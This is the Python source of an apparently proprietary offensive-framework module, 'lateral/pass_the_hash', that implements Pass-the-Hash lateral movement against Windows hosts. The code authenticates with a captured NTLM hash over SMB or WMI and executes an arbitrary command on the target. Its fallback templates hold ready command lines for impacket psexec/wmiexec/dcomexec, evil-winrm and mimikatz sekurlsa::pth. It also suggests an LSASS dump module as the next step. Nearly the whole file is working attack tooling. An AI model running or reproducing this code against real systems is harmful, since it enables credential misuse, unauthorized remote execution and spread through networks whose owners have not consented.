"""
winxploit.modules.lateral.pass_the_hash - Pass-the-Hash Wrapper
================================================================

Implements the Pass-the-Hash (PtH) technique using Winxploit's native
transport layer for direct NTLM hash authentication.  Instead of shelling
out to ``impacket-psexec`` or ``evil-winrm`` CLI tools, this module uses
``SmbTransport`` and ``WmiTransport`` directly, which handle pass-the-hash
natively through Impacket's ``SMBConnection`` and ``DCOMConnection``.

**Mechanism**: Pass-the-Hash exploits the NTLM authentication protocol's
design where the actual password is never transmitted -- only its hash.
By injecting the NTLM hash into the authentication process, an attacker
can authenticate as any user whose hash they possess without knowing
the plaintext password.

This module:
1. Accepts an NTLM hash and target transport.
2. Creates the appropriate native transport (``SmbTransport`` or
   ``WmiTransport``) with the hash-based credential.
3. Connects and executes the command directly via the transport layer.
4. Falls back to Impacket CLI tools (``psexec.py``, ``wmiexec.py``, etc.)
   if the native transport is unavailable.

**Native transport advantages**:
- No dependency on CLI wrappers or subprocess calls.
- Direct Impacket library integration for reliable PTH.
- Consistent error handling and output collection.
- Works with both SMB and WMI protocols natively.

OPSEC considerations:
    - **Varies by transport**: The OPSEC profile depends on the selected
      transport (SMB, WMI, WinRM, DCOM).
    - NTLM authentication events are logged (Event ID 4624, 4625).
    - Pass-the-Hash detection rules look for specific NTLM patterns.
    - Some EDR products can detect tools injecting hashes into LSASS.

Prerequisites:
    - A valid NTLM hash (LM:NT or :NT format).
    - Target host accessible over the selected transport.
    - Target account must have appropriate privileges.

MITRE ATT&CK:
    - T1550.002 (Use Alternate Authentication Material: Pass the Hash)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Conditional transport imports
# ---------------------------------------------------------------------------

try:
    from winxploit.transport.base import (
        Credential,
        TransportConfig,
    )

    _HAS_TRANSPORT_BASE = True
except ImportError:
    _HAS_TRANSPORT_BASE = False

try:
    from winxploit.transport.smb import SmbTransport

    _HAS_SMB_TRANSPORT = True
except ImportError:
    _HAS_SMB_TRANSPORT = False

try:
    from winxploit.transport.wmi import WmiTransport

    _HAS_WMI_TRANSPORT = True
except ImportError:
    _HAS_WMI_TRANSPORT = False

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TRANSPORT_PORTS = {
    "smb": 445,
    "wmi": 135,
    "winrm": 5985,
    "dcom": 135,
}

_TRANSPORT_MODULES = {
    "smb": "lateral/psexec",
    "wmi": "lateral/wmiexec",
    "winrm": "lateral/winrm",
    "dcom": "lateral/dcomexec",
}

# Impacket CLI fallback command templates (used when native transport
# is unavailable).
_IMPACKET_PTH_SMB = (
    'python3 -m impacket.psexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

_IMPACKET_PTH_WMI = (
    'python3 -m impacket.wmiexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

_IMPACKET_PTH_DCOM = (
    'python3 -m impacket.dcomexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

# PowerShell pass-the-hash via sekurlsa::pth
_MIMIKATZ_PTH = (
    'sekurlsa::pth /user:{username} /domain:{domain} '
    '/ntlm:{nt_hash} /run:"{command}"'
)

# WinRM with hash-based authentication
_PS_WINRM_PTH = (
    'powershell.exe -NoProfile -Command "'
    "Invoke-Command -ComputerName '{host}' "
    "-ScriptBlock {{ {command} }} "
    "-Authentication NegotiateWithImplicitCredential"
    '"'
)


class PassTheHashModule(BaseModule):
    """Pass-the-Hash lateral movement via native transport layer.

    This module uses Winxploit's transport layer (``SmbTransport``,
    ``WmiTransport``) to perform hash-based authentication directly,
    without shelling out to Impacket CLI tools or ``wmic.exe``.

    Supported transports:

    - **SMB**: Uses ``SmbTransport`` with ``Credential(ntlm_hash=...)`` for
      native NTLM hash authentication via Impacket's ``SMBConnection``.
    - **WMI**: Uses ``WmiTransport`` with ``Credential(ntlm_hash=...)`` for
      native hash-based DCOM authentication.
    - **WinRM**: Falls back to ``evil-winrm`` or PowerShell (no native
      transport yet).
    - **DCOM**: Falls back to Impacket CLI ``dcomexec.py``.

    **Workflow**:
    1. Parse and validate the NTLM hash.
    2. Create the appropriate native transport with hash-based credential.
    3. Connect and execute the command via the transport layer.
    4. Collect output and disconnect.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/pass_the_hash"
    description = (
        "Pass-the-Hash wrapper -- use NTLM hash with any supported "
        "lateral movement transport (SMB, WMI, WinRM, DCOM)"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1550/002/",
        "https://www.ired.team/offensive-security/lateral-movement/lateral-movement-via-psexec",
        "https://github.com/fortra/impacket",
    ]
    mitre_attack = ["T1550.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "NTLM authentication events (Event ID 4624, 4625)",
        "Transport-specific artifacts (varies by selected transport)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _lm_hash: str = ""
    _nt_hash: str = ""
    _transport: Any = None  # Native transport instance

    def __init__(self) -> None:
        self._transport = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="NTLM_HASH",
            description=(
                "NTLM hash in LM:NT or :NT format "
                "(e.g., aad3b435b51404eeaad3b435b51404ee:"
                "31d6cfe0d16ae931b73c59d7e0c089c0)"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="TRANSPORT",
            description="Lateral movement transport to use",
            option_type=OptionType.ENUM,
            required=True,
            default="smb",
            choices=["smb", "wmi", "winrm", "dcom"],
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )

    # ======================================================================
    # Native transport helpers
    # ======================================================================

    def _build_credential(self) -> Any:
        """Build a ``Credential`` DTO with the NTLM hash."""
        if not _HAS_TRANSPORT_BASE:
            return None

        ntlm_hash = f"{self._lm_hash}:{self._nt_hash}"

        return Credential(
            username=self.get_option("USERNAME"),
            password="",
            domain=self.get_option("DOMAIN") or ".",
            ntlm_hash=ntlm_hash,
        )

    def _build_transport_config(
        self, host: str, port: int
    ) -> Any:
        """Build a ``TransportConfig`` for the target."""
        if not _HAS_TRANSPORT_BASE:
            return None

        return TransportConfig(
            host=host,
            port=port,
            timeout=30,
        )

    async def _pth_smb(self, host: str, command: str) -> dict[str, Any]:
        """Pass-the-hash via native ``SmbTransport``.

        Returns dict with ``success``, ``error``, ``output`` keys.
        """
        if not _HAS_SMB_TRANSPORT or not _HAS_TRANSPORT_BASE:
            return {
                "success": False,
                "error": "SmbTransport not available (Impacket not installed)",
                "output": "",
            }

        transport = SmbTransport()
        config = self._build_transport_config(host, 445)
        credential = self._build_credential()

        try:
            await transport.connect(config, credential)
            self._transport = transport

            result = await transport.execute(command, timeout=60)

            return {
                "success": True,
                "error": "",
                "output": result.stdout or "",
            }
        except Exception as exc:
            return {
                "success": False,
                "error": str(exc),
                "output": "",
            }
        finally:
            try:
                await transport.disconnect()
            except Exception:
                pass
            self._transport = None

    async def _pth_wmi(self, host: str, command: str) -> dict[str, Any]:
        """Pass-the-hash via native ``WmiTransport``.

        Returns dict with ``success``, ``error``, ``output`` keys.
        """
        if not _HAS_WMI_TRANSPORT or not _HAS_TRANSPORT_BASE:
            return {
                "success": False,
                "error": (
                    "WmiTransport not available (Impacket not installed)"
                ),
                "output": "",
            }

        transport = WmiTransport()
        config = self._build_transport_config(host, 135)
        credential = self._build_credential()

        try:
            await transport.connect(config, credential)
            self._transport = transport

            result = await transport.execute(command, timeout=60)

            return {
                "success": True,
                "error": "",
                "output": result.stdout or "",
            }
        except Exception as exc:
            return {
                "success": False,
                "error": str(exc),
                "output": "",
            }
        finally:
            try:
                await transport.disconnect()
            except Exception:
                pass
            self._transport = None

    async def _pth_cli_fallback(
        self,
        session: Any,
        host: str,
        transport: str,
        command: str,
    ) -> dict[str, Any]:
        """Fallback: execute PTH via Impacket CLI tools (subprocess).

        Returns dict with ``success``, ``error``, ``output`` keys.
        """
        username = self.get_option("USERNAME")
        domain = self.get_option("DOMAIN") or "."

        # Check tool availability
        tool_map = {
            "smb": "psexec.py",
            "wmi": "wmiexec.py",
            "dcom": "dcomexec.py",
            "winrm": "evil-winrm",
        }
        tool_name = tool_map.get(transport, "psexec.py")
        tool_available = await self._check_tool_available(
            session, tool_name
        )
        if not tool_available:
            return {
                "success": False,
                "error": (
                    f"Required tool '{tool_name}' not found. "
                    f"Install Impacket ('pip install impacket') or "
                    f"evil-winrm as appropriate."
                ),
                "output": "",
            }

        if transport == "smb":
            pth_cmd = _IMPACKET_PTH_SMB.format(
                lm_hash=self._lm_hash, nt_hash=self._nt_hash,
                domain=domain, username=username,
                host=host, command=command,
            )
        elif transport == "wmi":
            pth_cmd = _IMPACKET_PTH_WMI.format(
                lm_hash=self._lm_hash, nt_hash=self._nt_hash,
                domain=domain, username=username,
                host=host, command=command,
            )
        elif transport == "dcom":
            pth_cmd = _IMPACKET_PTH_DCOM.format(
                lm_hash=self._lm_hash, nt_hash=self._nt_hash,
                domain=domain, username=username,
                host=host, command=command,
            )
        elif transport == "winrm":
            pth_cmd = (
                f"evil-winrm -i {host} -u {username} "
                f"-H {self._nt_hash} -e '{command}'"
            )
        else:
            return {
                "success": False,
                "error": f"Unknown transport: {transport}",
                "output": "",
            }

        stdout, stderr, rc = await self._exec(session, pth_cmd)

        if rc != 0:
            error_msg = (
                stderr.strip() or stdout.strip() or f"Exit code {rc}"
            )
            if stdout and len(stdout.strip()) > 10:
                return {
                    "success": True,
                    "error": "",
                    "output": stdout.strip(),
                }
            return {"success": False, "error": error_msg, "output": ""}

        return {
            "success": True,
            "error": "",
            "output": stdout.strip() if stdout else "",
        }

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the hash format and test transport connectivity.

        Probes:
        1. Parse and validate the NTLM hash format.
        2. Determine the target port for the selected transport.
        3. Test TCP connectivity to the transport port.
        """
        rhost = self.get_option("RHOST")
        ntlm_hash = self.get_option("NTLM_HASH")
        transport = self.get_option("TRANSPORT")

        # Validate hash format
        if not self._parse_hash(ntlm_hash):
            return CheckResult.not_vulnerable(
                details=(
                    f"Invalid NTLM hash format: {ntlm_hash}. "
                    f"Expected LM:NT or :NT format."
                )
            )

        # Determine port
        port = _TRANSPORT_PORTS.get(transport, 445)

        try:
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Transport port {port} ({transport}) is not "
                        f"reachable on {rhost}"
                    )
                )

            # Check if native transport is available
            native_available = False
            if transport == "smb" and _HAS_SMB_TRANSPORT:
                native_available = True
            elif transport in ("wmi", "dcom") and _HAS_WMI_TRANSPORT:
                native_available = True

            transport_note = (
                "native transport available"
                if native_available
                else "CLI fallback will be used"
            )

            return CheckResult.likely_vulnerable(
                confidence=0.8,
                details=(
                    f"NTLM hash is valid, transport port {port} "
                    f"({transport}) is accessible on {rhost}. "
                    f"Pass-the-Hash can be attempted ({transport_note})."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute Pass-the-Hash lateral movement.

        Execution flow:
        1. Parse and validate the NTLM hash.
        2. Attempt native transport execution (SMB or WMI).
        3. Fall back to Impacket CLI tools if native transport fails.
        4. Collect and return results.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append(
            "  Pass-the-Hash -- NTLM Hash-Based Lateral Movement"
        )
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        transport = self.get_option("TRANSPORT")
        command = self.get_option("COMMAND")

        # Parse hash
        if not self._parse_hash(ntlm_hash):
            return ModuleResult.failure(
                error=f"Invalid NTLM hash format: {ntlm_hash}"
            )

        # Sanitize user-supplied inputs
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        port = _TRANSPORT_PORTS.get(transport, 445)
        target_module = _TRANSPORT_MODULES.get(transport, "lateral/psexec")

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Target: {rhost}")
            output_lines.append(f"[*] Username: {domain}\\{username}")
            output_lines.append(
                f"[*] Hash: {self._lm_hash[:8]}...:"
                f"{self._nt_hash[:8]}..."
            )
            output_lines.append(
                f"[*] Transport: {transport} (port {port})"
            )
            output_lines.append(
                f"[*] Underlying module: {target_module}"
            )
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Test connectivity ------------------------------------
            output_lines.append(
                f"[*] Testing connectivity to {rhost}:{port} ..."
            )

            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=(
                        f"Transport port {port} ({transport}) is not "
                        f"reachable on {rhost}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Port {port} is accessible")
            output_lines.append("")

            # -- Step 3: Execute via native transport (primary) ----------------
            use_native = False
            exec_result: dict[str, Any] = {
                "success": False, "error": "", "output": ""
            }

            if transport == "smb" and _HAS_SMB_TRANSPORT and _HAS_TRANSPORT_BASE:
                output_lines.append(
                    "[*] Attempting native SMB transport (Impacket) ..."
                )
                exec_result = await self._pth_smb(rhost, command)
                if exec_result["success"]:
                    use_native = True
                    output_lines.append(
                        "[+] Pass-the-Hash via native SMB transport succeeded"
                    )
                else:
                    output_lines.append(
                        f"[!] Native SMB transport failed: "
                        f"{exec_result['error']}"
                    )
                    output_lines.append(
                        "[*] Falling back to CLI tools ..."
                    )

            elif transport in ("wmi", "dcom") and _HAS_WMI_TRANSPORT and _HAS_TRANSPORT_BASE:
                output_lines.append(
                    "[*] Attempting native WMI transport "
                    "(Impacket DCOM) ..."
                )
                exec_result = await self._pth_wmi(rhost, command)
                if exec_result["success"]:
                    use_native = True
                    output_lines.append(
                        "[+] Pass-the-Hash via native WMI transport "
                        "succeeded"
                    )
                else:
                    output_lines.append(
                        f"[!] Native WMI transport failed: "
                        f"{exec_result['error']}"
                    )
                    output_lines.append(
                        "[*] Falling back to CLI tools ..."
                    )

            # -- Step 4: Fallback to CLI tools if native failed ----------------
            if not use_native and not exec_result["success"]:
                output_lines.append(
                    f"[*] Executing Pass-the-Hash via {transport} "
                    f"CLI fallback ..."
                )
                exec_result = await self._pth_cli_fallback(
                    session, rhost, transport, command
                )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"Pass-the-Hash failed: {exec_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Pass-the-Hash execution completed")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"PtH via {transport} to {rhost}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"Pass-the-Hash via {transport} to {rhost} "
                        f"as {domain}\\{username}"
                        f"{' (native transport)' if use_native else ' (CLI fallback)'}"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Pass-the-Hash failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  Pass-the-Hash COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "username": f"{domain}\\{username}",
                "transport": transport,
                "port": port,
                "command": command,
                "command_output": cmd_output if cmd_output else "",
                "native_transport": use_native,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1550.002"],
            next_recommended=[
                "lateral/pass_the_ticket",
                "lateral/overpass_the_hash",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    def _parse_hash(self, ntlm_hash: str) -> bool:
        """Parse an NTLM hash string and store LM/NT components.

        Accepts formats:
        - ``LM_HASH:NT_HASH`` (32 hex chars each)
        - ``:NT_HASH`` (NT hash only, with leading colon)
        - ``NT_HASH`` (NT hash only, no colon)

        Returns:
            ``True`` if the hash was parsed successfully.
        """
        if not ntlm_hash:
            return False

        if ":" in ntlm_hash:
            parts = ntlm_hash.split(":", 1)
            self._lm_hash = (
                parts[0]
                if parts[0]
                else "aad3b435b51404eeaad3b435b51404ee"
            )
            self._nt_hash = parts[1]
        else:
            self._lm_hash = "aad3b435b51404eeaad3b435b51404ee"
            self._nt_hash = ntlm_hash

        # Validate NT hash: must be exactly 32 hex characters
        if len(self._nt_hash) != 32:
            return False

        try:
            int(self._nt_hash, 16)
        except ValueError:
            return False

        # Validate LM hash if provided (must be 32 hex chars)
        if self._lm_hash != "aad3b435b51404eeaad3b435b51404ee":
            if len(self._lm_hash) != 32:
                return False
            try:
                int(self._lm_hash, 16)
            except ValueError:
                return False

        return True

    async def _check_tool_available(
        self, session: Any, tool_name: str
    ) -> bool:
        """Check if a command-line tool is available on the system.

        Checks for both direct name and impacket-prefixed variants.
        """
        try:
            cmd = (
                f"which {tool_name} 2>/dev/null || "
                f"which impacket-{tool_name} 2>/dev/null"
            )
            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and bool(stdout.strip())
        except Exception:
            return False

    @staticmethod
    def format_hash(lm_hash: str, nt_hash: str) -> str:
        """Format LM:NT hash pair for display."""
        return f"{lm_hash}:{nt_hash}"

    @staticmethod
    def empty_lm_hash() -> str:
        """Return the standard empty LM hash."""
        return "aad3b435b51404eeaad3b435b51404ee"
